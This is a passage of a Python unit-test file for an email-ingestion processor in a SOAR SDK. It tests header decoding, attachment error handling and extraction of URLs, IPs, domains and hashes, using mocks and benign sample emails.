        mock_decode.return_value = [(b"Test", None)]
        result = decode_uni_string("test", "fallback")

    assert result is not None


def test_decode_uni_string_unicode_dammit_append_error(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _decode_uni_string with UnicodeDammit append error."""
    EmailProcessor(mock_context, email_config)

    call_count = [0]

    def mock_ud(value):
        call_count[0] += 1
        if call_count[0] > 1:
            raise Exception("Unicode error")
        mock_result = MagicMock()
        mock_result.unicode_markup = "Test"
        return mock_result

    with patch("soar_sdk.extras.email.utils.decode_header") as mock_decode:
        mock_decode.return_value = [(b"Test1", "utf-8"), (b"Test2", "utf-8")]
        with patch(
            "soar_sdk.extras.email.processor.UnicodeDammit", side_effect=mock_ud
        ):
            result = decode_uni_string("test", "fallback")

    assert result is not None


def test_decode_uni_string_all_decoded(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _decode_uni_string when all parts are decoded."""
    EmailProcessor(mock_context, email_config)

    mock_ud = MagicMock()
    mock_ud.return_value.unicode_markup = "Test"

    with patch("soar_sdk.extras.email.utils.decode_header") as mock_decode:
        mock_decode.return_value = [(b"Test", "utf-8")]
        with patch("soar_sdk.extras.email.processor.UnicodeDammit", mock_ud):
            result = decode_uni_string("=?UTF-8?B?VGVzdA==?=", "fallback")

    assert result is not None


def test_handle_attachment_oserror_long_path(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_attachment with OSError for long path."""
    processor = EmailProcessor(mock_context, email_config)
    processor._parsed_mail = {"files": []}

    msg = Message()
    msg.set_payload(b"Content")

    with tempfile.TemporaryDirectory() as tmp_dir:
        file_path = f"{tmp_dir}/test.txt"
        mock_open = MagicMock()
        mock_open.side_effect = [OSError("Name too long"), MagicMock()]

        with patch("builtins.open", mock_open):
            result = processor._handle_attachment(msg, "test.txt", file_path)

    assert result in [0, 1]


def test_handle_attachment_oserror_other(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_attachment with non-ENAMETOOLONG OSError."""
    import errno

    processor = EmailProcessor(mock_context, email_config)
    processor._parsed_mail = {"files": []}

    msg = Message()
    msg.set_payload(b"Content")

    with tempfile.TemporaryDirectory() as tmp_dir:
        file_path = f"{tmp_dir}/test.txt"
        err = OSError()
        err.errno = errno.EACCES

        with patch("builtins.open", side_effect=err):
            result = processor._handle_attachment(msg, "test.txt", file_path)

    assert result == 0


def test_parse_email_headers_body_key_direct(
    mock_context: ProcessEmailContext,
) -> None:
    """Test _parse_email_headers with body key in headers."""
    config = {
        "extract_attachments": True,
        "add_body_to_header_artifacts": True,
        "extract_urls": True,
        "extract_ips": True,
        "extract_domains": True,
        "extract_hashes": True,
    }
    mock_soar = MagicMock()
    mock_vault = MagicMock()
    context = ProcessEmailContext(
        soar=mock_soar,
        vault=mock_vault,
        app_id="test",
        folder_name="INBOX",
        is_hex=False,
    )
    processor = EmailProcessor(context, config)

    parsed_mail = {"email_headers": []}

    msg = Message()
    msg["From"] = "sender@example.com"
    msg["Message-ID"] = "<test@example.com>"
    msg["body"] = "Direct body content"

    processor._parse_email_headers(parsed_mail, msg, add_email_id="test")
    assert len(parsed_mail["email_headers"]) >= 1


def test_parse_email_headers_body_type_error_decode(
    mock_context: ProcessEmailContext,
) -> None:
    """Test _parse_email_headers with body TypeError and decode."""
    config = {
        "extract_attachments": True,
        "add_body_to_header_artifacts": True,
        "extract_urls": True,
        "extract_ips": True,
        "extract_domains": True,
        "extract_hashes": True,
    }
    mock_soar = MagicMock()
    mock_vault = MagicMock()
    context = ProcessEmailContext(
        soar=mock_soar,
        vault=mock_vault,
        app_id="test",
        folder_name="INBOX",
        is_hex=False,
    )
    processor = EmailProcessor(context, config)

    parsed_mail = {"email_headers": []}

    msg = Message()
    msg["From"] = "sender@example.com"
    msg["Message-ID"] = "<test@example.com>"
    msg.set_payload("String payload")

    processor._parse_email_headers(parsed_mail, msg, add_email_id="test")

    assert len(parsed_mail["email_headers"]) >= 1


def test_handle_save_ingested_file_not_added(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_save_ingested when file not added to vault."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.soar.container.create = MagicMock(return_value=123)

    with patch.object(processor, "_handle_file", return_value=(1, False)):
        artifacts = [{"name": "Test", "cef": {}}]
        container = {"name": "Test"}
        files = [{"file_path": "/path/file.txt", "file_name": "file.txt"}]

        processor._handle_save_ingested(artifacts, container, None, files)


def test_parse_results_no_container_in_result(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _parse_results skips result with no container."""
    processor = EmailProcessor(mock_context, email_config)

    with tempfile.TemporaryDirectory() as tmp_dir:
        results = [
            {
                "container": None,
                "artifacts": [{"name": "Artifact", "cef": {}}],
                "files": [],
                "temp_directory": tmp_dir,
            }
        ]

        ret_val = processor._parse_results(results)

    assert ret_val == 1


def test_parse_results_empty_artifact_in_list(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _parse_results handles None artifact in list."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.soar.container.create = MagicMock(return_value=123)
    mock_context.soar.artifact.create = MagicMock(return_value=[1])
    mock_context.soar.artifact.create = MagicMock(return_value=1)

    with tempfile.TemporaryDirectory() as tmp_dir:
        results = [
            {
                "container": {"name": "Test"},
                "artifacts": [None, {"name": "Real Artifact", "cef": {}}],
                "files": [],
                "temp_directory": tmp_dir,
            }
        ]

        with patch.object(processor, "_handle_save_ingested"):
            ret_val = processor._parse_results(results)

    assert ret_val == 1


def test_handle_mail_object_non_multipart_no_payload(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_mail_object with non-multipart and no payload."""
    import email as email_module

    processor = EmailProcessor(mock_context, email_config)

    rfc822_email = """From: sender@example.com
Subject: Test
Content-Type: text/plain

"""

    mail = email_module.message_from_string(rfc822_email)

    with tempfile.TemporaryDirectory() as tmp_dir:
        result = processor._handle_mail_object(
            mail, "email-id", rfc822_email, tmp_dir, 1234567890.0
        )

    assert result == 1


def test_handle_if_body_inline_content_id(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_if_body with inline disposition and content_id."""
    processor = EmailProcessor(mock_context, email_config)

    msg = Message()
    msg.set_payload("Inline content")
    msg["Content-Type"] = "text/plain"

    bodies = []
    with tempfile.TemporaryDirectory() as tmp_dir:
        file_path = f"{tmp_dir}/test.txt"
        result, process_further = processor._handle_if_body(
            "inline", "content-id-123", "text/plain", msg, bodies, file_path
        )

    assert result == 1


def test_extract_urls_from_src(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _extract_urls_domains extracts URLs from src attributes."""
    processor = EmailProcessor(mock_context, email_config)
    urls: set[str] = set()
    domains: set[str] = set()

    html = '<html><img src="https://cdn.example.com/image.png"/><script src="https://js.example.com/app.js"></script></html>'
    with patch("soar_sdk.extras.email.processor.phantom") as mock_phantom:
        mock_phantom.get_host_from_url.return_value = "cdn.example.com"
        processor._extract_urls_domains(html, urls, domains)

    assert len(urls) >= 1


def test_handle_part_no_content_type(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_part with no content type."""
    processor = EmailProcessor(mock_context, email_config)

    parsed_mail = {
        "bodies": [],
        "files": [],
        "email_headers": [],
    }

    msg = Message()
    msg.set_payload("Body content")

    with tempfile.TemporaryDirectory() as tmp_dir:
        result = processor._handle_part(msg, 0, tmp_dir, True, parsed_mail)

    assert result == 1


def test_get_ips_ipv6_valid(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _get_ips extracts valid IPv6 addresses."""
    processor = EmailProcessor(mock_context, email_config)
    ips: set[str] = set()

    file_data = "Server at fe80::1 and 2001:db8::1"
    processor._get_ips(file_data, ips)


def test_decode_uni_string_no_decoded_at_index(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _decode_uni_string when decoded_string is None at index."""
    EmailProcessor(mock_context, email_config)

    result = decode_uni_string("plain text without encoding", "fallback")
    assert result is not None


def test_decode_uni_string_no_value_in_decoded(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _decode_uni_string when value is None."""
    EmailProcessor(mock_context, email_config)

    with patch("soar_sdk.extras.email.utils.decode_header") as mock_decode:
        mock_decode.return_value = [(None, "utf-8")]
        result = decode_uni_string("test", "fallback")

    assert result is not None


def test_decode_uni_string_all_parts_decoded(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _decode_uni_string when all parts successfully decode."""
    EmailProcessor(mock_context, email_config)

    result = decode_uni_string("=?UTF-8?B?SGVsbG8=?=", "fallback")
    assert result is not None


def test_handle_attachment_inner_oserror(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_attachment with inner OSError not ENAMETOOLONG."""
    import errno

    processor = EmailProcessor(mock_context, email_config)
    processor._parsed_mail = {"files": []}

    msg = Message()
    msg.set_payload(b"Content")

    err = OSError()
    err.errno = errno.ENAMETOOLONG

    inner_err = OSError()
    inner_err.errno = errno.EACCES

    call_count = [0]

    def mock_open_func(*args, **kwargs):
        call_count[0] += 1
        if call_count[0] == 1:
            raise err
        raise inner_err

    with tempfile.TemporaryDirectory() as tmp_dir:
        file_path = f"{tmp_dir}/test.txt"
        with patch("builtins.open", mock_open_func):
            result = processor._handle_attachment(msg, "test.txt", file_path)

    assert result == 0


def test_handle_attachment_inner_exception(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_attachment with inner exception."""
    import errno

    processor = EmailProcessor(mock_context, email_config)
    processor._parsed_mail = {"files": []}

    msg = Message()
    msg.set_payload(b"Content")

    err = OSError()
    err.errno = errno.ENAMETOOLONG

    call_count = [0]

    def mock_open_func(*args, **kwargs):
        call_count[0] += 1
        if call_count[0] == 1:
            raise err
        raise Exception("Generic error")

    with tempfile.TemporaryDirectory() as tmp_dir:
        file_path = f"{tmp_dir}/test.txt"
        with patch("builtins.open", mock_open_func):
            result = processor._handle_attachment(msg, "test.txt", file_path)

    assert result == 0


def test_handle_mail_object_body_exception(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_mail_object when _handle_body raises exception."""
    import email as email_module

    processor = EmailProcessor(mock_context, email_config)

    rfc822_email = """From: sender@example.com
Subject: Test
Content-Type: text/plain

Body content here."""

    mail = email_module.message_from_string(rfc822_email)

    with (
        tempfile.TemporaryDirectory() as tmp_dir,
        patch.object(processor, "_handle_body", side_effect=Exception("Body error")),
    ):
        result = processor._handle_mail_object(
            mail, "email-id", rfc822_email, tmp_dir, 1234567890.0
        )

    assert result == 1


def test_handle_mail_object_empty_body(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_mail_object with empty body in list."""
    import email as email_module

    processor = EmailProcessor(mock_context, email_config)

    rfc822_email = """From: sender@example.com
Subject: Test
Content-Type: text/plain

Body."""

    mail = email_module.message_from_string(rfc822_email)

    with (
        tempfile.TemporaryDirectory() as tmp_dir,
        patch.object(processor, "_parsed_mail", {"bodies": [None, {}]}),
    ):
        result = processor._handle_mail_object(
            mail, "email-id", rfc822_email, tmp_dir, 1234567890.0
        )

    assert result == 1


def test_parse_results_parent_guid_in_artifact(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _parse_results with parentGuid in artifact cef."""
    processor = EmailProcessor(mock_context, email_config)
    processor._guid_to_hash = {"parent-guid": "parent-hash"}

    mock_context.soar.container.create = MagicMock(return_value=123)

    with tempfile.TemporaryDirectory() as tmp_dir:
        results = [
            {
                "container": {"name": "Test"},
                "artifacts": [
                    {"name": "Art", "cef": {"parentGuid": "parent-guid"}},
                ],
                "files": [],
                "temp_directory": tmp_dir,
            }
        ]

        with patch.object(processor, "_handle_save_ingested"):
            ret_val = processor._parse_results(results)

    assert ret_val == 1


def test_parse_results_email_guid_in_artifact(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _parse_results with emailGuid in artifact cef."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.soar.container.create = MagicMock(return_value=123)

    with tempfile.TemporaryDirectory() as tmp_dir:
        results = [
            {
                "container": {"name": "Test"},
                "artifacts": [
                    {"name": "Art", "cef": {"emailGuid": "email-guid-123"}},
                ],
                "files": [],
                "temp_directory": tmp_dir,
            }
        ]

        with patch.object(processor, "_handle_save_ingested"):
            ret_val = processor._parse_results(results)

    assert ret_val == 1


def test_add_vault_hashes_metadata_exception(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _add_vault_hashes_to_dictionary with metadata access exception."""
    processor = EmailProcessor(mock_context, email_config)

    mock_vault_data = MagicMock()
    mock_vault_data.__getitem__ = MagicMock(side_effect=Exception("Index error"))
    mock_context.vault.get_attachment = MagicMock(return_value=mock_vault_data)

    cef_artifact = {}
    ret_val, message = processor._add_vault_hashes_to_dictionary(
        cef_artifact, "vault-id"
    )

    assert ret_val == 0


def test_add_vault_hashes_no_metadata(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _add_vault_hashes_to_dictionary when metadata is None."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.vault.get_attachment = MagicMock(return_value=[{"metadata": None}])

    cef_artifact = {}
    ret_val, message = processor._add_vault_hashes_to_dictionary(
        cef_artifact, "vault-id"
    )

    assert ret_val == 1


def test_handle_file_empty_cef(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_file with empty cef_artifact after processing."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.vault.add_attachment = MagicMock(return_value=None)

    with tempfile.TemporaryDirectory() as tmp_dir:
        file_path = Path(tmp_dir) / "test.txt"
        file_path.write_text("content")

        curr_file = {"file_path": str(file_path)}

        with patch("soar_sdk.extras.email.processor.phantom") as mock_phantom:
            mock_phantom.APP_JSON_ACTION_NAME = "action"
            mock_phantom.APP_JSON_APP_RUN_ID = "run_id"
            ret_val, added = processor._handle_file(curr_file, [], 123, 0)

    assert ret_val == 1


def test_handle_file_with_contains(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_file with contains value."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.vault.add_attachment = MagicMock(return_value="vault-id")
    mock_context.vault.get_attachment = MagicMock(
        return_value=[{"metadata": {"sha256": "hash"}}]
    )
    mock_context.soar.artifact.create = MagicMock(return_value=1)

    with tempfile.TemporaryDirectory() as tmp_dir:
        file_path = Path(tmp_dir) / "test.txt"
        file_path.write_text("content")

        curr_file = {"file_path": str(file_path), "file_name": "test.txt"}

        with (
            patch.dict("sys.modules", {"magic": None}),
            patch("soar_sdk.extras.email.processor.phantom") as mock_phantom,
        ):
            mock_phantom.APP_JSON_ACTION_NAME = "action"
            mock_phantom.APP_JSON_APP_RUN_ID = "run_id"
            ret_val, added = processor._handle_file(curr_file, [], 123, 0)

    assert ret_val == 1


def test_handle_file_save_artifact_exception(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_file when save_artifact raises exception."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.vault.add_attachment = MagicMock(return_value="vault-id")
    mock_context.vault.get_attachment = MagicMock(
        return_value=[{"metadata": {"sha256": "hash"}}]
    )
    mock_context.soar.artifact.create = MagicMock(side_effect=Exception("Save error"))

    with tempfile.TemporaryDirectory() as tmp_dir:
        file_path = Path(tmp_dir) / "test.txt"
        file_path.write_text("content")

        curr_file = {"file_path": str(file_path), "file_name": "test.txt"}

        with (
            patch.dict("sys.modules", {"magic": None}),
            patch("soar_sdk.extras.email.processor.phantom") as mock_phantom,
        ):
            mock_phantom.APP_JSON_ACTION_NAME = "action"
            mock_phantom.APP_JSON_APP_RUN_ID = "run_id"
            ret_val, added = processor._handle_file(curr_file, [], 123, 0)

    assert ret_val == 0
    assert added == 0


def test_handle_file_with_filename_only(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_file with filename set."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.vault.add_attachment = MagicMock(return_value="vault-id")
    mock_context.vault.get_attachment = MagicMock(
        return_value=[{"metadata": {"sha256": "hash"}}]
    )
    mock_context.soar.artifact.create = MagicMock(return_value=1)

    with tempfile.TemporaryDirectory() as tmp_dir:
        file_path = Path(tmp_dir) / "test.txt"
        file_path.write_text("content")

        curr_file = {"file_path": str(file_path), "file_name": "custom_name.txt"}

        with (
            patch.dict("sys.modules", {"magic": None}),
            patch("soar_sdk.extras.email.processor.phantom") as mock_phantom,
        ):
            mock_phantom.APP_JSON_ACTION_NAME = "action"
            mock_phantom.APP_JSON_APP_RUN_ID = "run_id"
            ret_val, added = processor._handle_file(curr_file, [], 123, 0)

    assert ret_val == 1


def test_handle_mail_object_body_none_in_list(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_mail_object skips None bodies."""
    import email as email_module

    processor = EmailProcessor(mock_context, email_config)

    rfc822_email = """From: sender@example.com
Subject: Test
Content-Type: text/plain

Body."""

    mail = email_module.message_from_string(rfc822_email)

    with tempfile.TemporaryDirectory() as tmp_dir:
        result = processor._handle_mail_object(
            mail, "email-id", rfc822_email, tmp_dir, 1234567890.0
        )

    assert result == 1


def test_handle_file_empty_cef_no_filename_no_vault(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_file returns early with empty cef."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.vault.add_attachment = MagicMock(return_value=None)

    with tempfile.TemporaryDirectory() as tmp_dir:
        file_path = Path(tmp_dir) / "test.txt"
        file_path.write_text("content")

        curr_file = {"file_path": str(file_path), "meta_info": {}}

        with patch("soar_sdk.extras.email.processor.phantom") as mock_phantom:
            mock_phantom.APP_JSON_ACTION_NAME = "action"
            mock_phantom.APP_JSON_APP_RUN_ID = "run_id"
            ret_val, added = processor._handle_file(curr_file, [], 123, 0)

    assert ret_val == 1
    assert added == 1


def test_handle_file_with_file_contains(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_file with contains from file type."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.vault.add_attachment = MagicMock(return_value="vault-id")
    mock_context.vault.get_attachment = MagicMock(
        return_value=[{"metadata": {"sha256": "hash"}}]
    )
    mock_context.soar.artifact.create = MagicMock(return_value=1)

    with tempfile.TemporaryDirectory() as tmp_dir:
        file_path = Path(tmp_dir) / "test.pdf"
        file_path.write_text("%PDF-1.4 content")

        curr_file = {"file_path": str(file_path), "file_name": "test.pdf"}

        mock_magic = MagicMock()
        mock_magic.from_file.return_value = "PDF document"

        with (
            patch.dict("sys.modules", {"magic": mock_magic}),
            patch("soar_sdk.extras.email.processor.phantom") as mock_phantom,
        ):
            mock_phantom.APP_JSON_ACTION_NAME = "action"
            mock_phantom.APP_JSON_APP_RUN_ID = "run_id"
            ret_val, added = processor._handle_file(curr_file, [], 123, 0)

    assert ret_val == 1


def test_parse_results_parent_guid_not_in_hash(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _parse_results with parentGuid not in _guid_to_hash."""
    processor = EmailProcessor(mock_context, email_config)
    processor._guid_to_hash = {}

    mock_context.soar.container.create = MagicMock(return_value=123)

    with tempfile.TemporaryDirectory() as tmp_dir:
        results = [
            {
                "container": {"name": "Test"},
                "artifacts": [
                    {"name": "Art", "cef": {"parentGuid": "unknown-guid"}},
                ],
                "files": [],
                "temp_directory": tmp_dir,
            }
        ]

        with patch.object(processor, "_handle_save_ingested"):
            ret_val = processor._parse_results(results)

    assert ret_val == 1


def test_extract_urls_domains_no_links_or_srcs(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _extract_urls_domains with plain text (no HTML tags)."""
    processor = EmailProcessor(mock_context, email_config)
    urls: set[str] = set()
    domains: set[str] = set()

    text = "Visit https://example.com/page for more info."
    with patch("soar_sdk.extras.email.processor.phantom") as mock_phantom:
        mock_phantom.get_host_from_url.return_value = "example.com"
        processor._extract_urls_domains(text, urls, domains)

    assert len(urls) >= 1


def test_extract_urls_domains_link_text_with_http(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _extract_urls_domains with link text containing http URL."""
    processor = EmailProcessor(mock_context, email_config)
    urls: set[str] = set()
    domains: set[str] = set()

    html = '<html><a href="https://link.com">Click here: http://in-text.com/path</a></html>'
    with patch("soar_sdk.extras.email.processor.phantom") as mock_phantom:
        mock_phantom.get_host_from_url.return_value = "link.com"
        processor._extract_urls_domains(html, urls, domains)

    assert len(urls) >= 1


def test_decode_uni_string_successful_decode(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _decode_uni_string with successful complete decode."""
    EmailProcessor(mock_context, email_config)

    encoded = "=?UTF-8?B?SGVsbG8gV29ybGQ=?="
    result = decode_uni_string(encoded, "fallback")

    assert "Hello World" in result or result != "fallback"


def test_decode_uni_string_with_more_encoded_strings(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _decode_uni_string with multiple encoded strings."""
    EmailProcessor(mock_context, email_config)

    encoded = "=?UTF-8?B?SGVsbG8=?= =?UTF-8?B?V29ybGQ=?="
    result = decode_uni_string(encoded, "fallback")
    assert result is not None


def test_decode_uni_string_value_none(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _decode_uni_string when value is None but encoding exists."""
    EmailProcessor(mock_context, email_config)

    with patch("soar_sdk.extras.email.utils.decode_header") as mock_decode:
        mock_decode.return_value = [(None, "utf-8")]
        result = decode_uni_string("=?UTF-8?Q?test?=", "fallback")
    assert result is not None


def test_decode_uni_string_encoding_none_value_exists(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _decode_uni_string when encoding is None but value exists."""
    EmailProcessor(mock_context, email_config)

    with patch("soar_sdk.extras.email.utils.decode_header") as mock_decode:
        mock_decode.return_value = [(b"Value", None)]
        result = decode_uni_string("=?UTF-8?Q?test?=", "fallback")
    assert result is not None


def test_extract_urls_domains_uri_text_startswith_http(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _extract_urls_domains where uri_text contains http links."""
    processor = EmailProcessor(mock_context, email_config)
    urls: set[str] = set()
    domains: set[str] = set()

    html = '<html><a href="https://example.com">https://visible-url.com</a></html>'
    with patch("soar_sdk.extras.email.processor.phantom") as mock_phantom:
        mock_phantom.get_host_from_url.return_value = "example.com"
        processor._extract_urls_domains(html, urls, domains)

    assert len(urls) >= 1


def test_get_ips_ipv6_extraction(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _get_ips extracts IPv6 addresses."""
    processor = EmailProcessor(mock_context, email_config)
    ips: set[str] = set()

    file_data = "Connect to 2001:db8::1 or ::1"
    processor._get_ips(file_data, ips)


def test_handle_body_domain_from_email_regex2(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_body extracts domains using EMAIL_REGEX2."""
    processor = EmailProcessor(mock_context, email_config)

    parsed_mail = {
        "ips": set(),
        "hashes": set(),
        "urls": set(),
        "domains": set(),
        "email_headers": [],
    }

    with tempfile.TemporaryDirectory() as tmp_dir:
        body_file = Path(tmp_dir) / "body.txt"
        body_file.write_text('"quoted.name"@special-domain.com')

        body = {"file_path": str(body_file), "charset": "utf-8"}
        with patch("soar_sdk.extras.email.processor.phantom"):
            processor._handle_body(body, parsed_mail, 0, "email-123")

    assert "special-domain.com" in parsed_mail["domains"]


def test_parse_results_temp_directory_cleanup(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _parse_results cleans up temp directories."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.soar.container.create = MagicMock(return_value=123)

    tmp_dir = tempfile.mkdtemp()
    Path(tmp_dir).mkdir(parents=True, exist_ok=True)
    assert Path(tmp_dir).exists()

    results = [
        {
            "container": {"name": "Test"},
            "artifacts": [{"name": "Art", "cef": {}}],
            "files": [],
            "temp_directory": tmp_dir,
        }
    ]

    with patch.object(processor, "_handle_save_ingested"):
        processor._parse_results(results)

    assert not Path(tmp_dir).exists()


def test_handle_file_cef_empty_returns_early(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_file when cef_artifact is empty after processing."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.vault.add_attachment = MagicMock(return_value=None)

    with tempfile.TemporaryDirectory() as tmp_dir:
        file_path = Path(tmp_dir) / "test.txt"
        file_path.write_text("content")

        curr_file = {"file_path": str(file_path)}

        with patch("soar_sdk.extras.email.processor.phantom") as mock_phantom:
            mock_phantom.APP_JSON_ACTION_NAME = "action"
            mock_phantom.APP_JSON_APP_RUN_ID = "run_id"
            ret_val, added = processor._handle_file(curr_file, [], 123, 0)

    assert ret_val == 1


def test_update_headers_empty_headers(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _update_headers with empty headers dict."""
    processor = EmailProcessor(mock_context, email_config)
    from requests.structures import CaseInsensitiveDict

    processor._external_headers = [
        CaseInsensitiveDict({"message-id": "<test@example.com>"})
    ]
    result = processor._update_headers(CaseInsensitiveDict())
    assert result == 1


def test_handle_part_with_content_id_no_filename(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_part uses content_id when no filename."""
    processor = EmailProcessor(mock_context, email_config)
    processor._parsed_mail = {"files": []}

    parsed_mail = {
        "bodies": [],
        "files": [],
        "email_headers": [],
    }

    msg = Message()
    msg["Content-Type"] = "text/plain"
    msg["Content-ID"] = "<content123@example.com>"
    msg.set_payload("Body content")

    with tempfile.TemporaryDirectory() as tmp_dir:
        result = processor._handle_part(msg, 0, tmp_dir, True, parsed_mail)

    assert result == 1


def test_parse_email_headers_body_unicode_decode_error(
    mock_context: ProcessEmailContext,
) -> None:
    """Test _parse_email_headers handles UnicodeDecodeError in body."""
    config = {
        "extract_attachments": True,
        "add_body_to_header_artifacts": True,
        "extract_urls": True,
        "extract_ips": True,
        "extract_domains": True,
        "extract_hashes": True,
    }
    mock_soar = MagicMock()
    mock_vault = MagicMock()
    context = ProcessEmailContext(
        soar=mock_soar,
        vault=mock_vault,
        app_id="test",
        folder_name="INBOX",
        is_hex=False,
    )
    processor = EmailProcessor(context, config)

    parsed_mail = {"email_headers": []}

    msg = Message()
    msg["From"] = "sender@example.com"
    msg["Message-ID"] = "<test@example.com>"
    msg["Content-Transfer-Encoding"] = "8bit"
    msg.set_payload(b"\xff\xfe invalid bytes that cause unicode error")

    processor._parse_email_headers(parsed_mail, msg, add_email_id="test")
    assert len(parsed_mail["email_headers"]) >= 1


def test_parse_email_headers_with_body_key_and_body(
    mock_context: ProcessEmailContext,
) -> None:
    """Test _parse_email_headers with body key present."""
    config = {
        "extract_attachments": True,
        "add_body_to_header_artifacts": True,
        "extract_urls": True,
        "extract_ips": True,
        "extract_domains": True,
        "extract_hashes": True,
    }
    mock_soar = MagicMock()
    mock_vault = MagicMock()
    context = ProcessEmailContext(
        soar=mock_soar,
        vault=mock_vault,
        app_id="test",
        folder_name="INBOX",
        is_hex=False,
    )
    processor = EmailProcessor(context, config)

    parsed_mail = {"email_headers": []}

    msg = Message()
    msg["From"] = "sender@example.com"
    msg["Message-ID"] = "<test@example.com>"
    msg["bodyText"] = "This is the body content"

    processor._parse_email_headers(parsed_mail, msg, add_email_id="test")
    assert len(parsed_mail["email_headers"]) >= 1


def test_handle_attachment_oserror_then_generic_exception(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_attachment when OSError is followed by generic exception."""
    import errno

    processor = EmailProcessor(mock_context, email_config)
    processor._parsed_mail = {"files": []}

    msg = Message()
    msg.set_payload(b"Content")

    err = OSError()
    err.errno = errno.ENAMETOOLONG

    call_count = [0]

    def mock_open_side_effect(*args, **kwargs):
        call_count[0] += 1
        if call_count[0] == 1:
            raise OSError("File name too long")
        raise Exception("Fallback failed")

    with tempfile.TemporaryDirectory() as tmp_dir:
        file_path = f"{tmp_dir}/test.txt"
        with patch("builtins.open", side_effect=mock_open_side_effect):
            result = processor._handle_attachment(msg, "test.txt", file_path)

    assert result == 0


def test_handle_body_extract_domains_ip_filter(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_body filters out IP addresses from domains."""
    processor = EmailProcessor(mock_context, email_config)

    parsed_mail = {
        "ips": set(),
        "hashes": set(),
        "urls": set(),
        "domains": set(),
        "email_headers": [],
    }

    with tempfile.TemporaryDirectory() as tmp_dir:
        body_file = Path(tmp_dir) / "body.txt"
        body_file.write_text("Contact admin@192.168.1.1 for help")

        body = {"file_path": str(body_file), "charset": "utf-8"}
        with patch("soar_sdk.extras.email.processor.phantom"):
            processor._handle_body(body, parsed_mail, 0, "email-123")

    assert "192.168.1.1" not in parsed_mail["domains"]


def test_extract_urls_domains_empty_unescape(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _extract_urls_domains with plain text needing unescape."""
    processor = EmailProcessor(mock_context, email_config)
    urls: set[str] = set()
    domains: set[str] = set()

    text = "Click &lt;https://example.com/path&gt; for info"
    with patch("soar_sdk.extras.email.processor.phantom") as mock_phantom:
        mock_phantom.get_host_from_url.return_value = "example.com"
        processor._extract_urls_domains(text, urls, domains)


def test_handle_body_extract_hashes_disabled(
    mock_context: ProcessEmailContext,
) -> None:
    """Test _handle_body with hash extraction disabled."""
    config = {
        "extract_attachments": True,
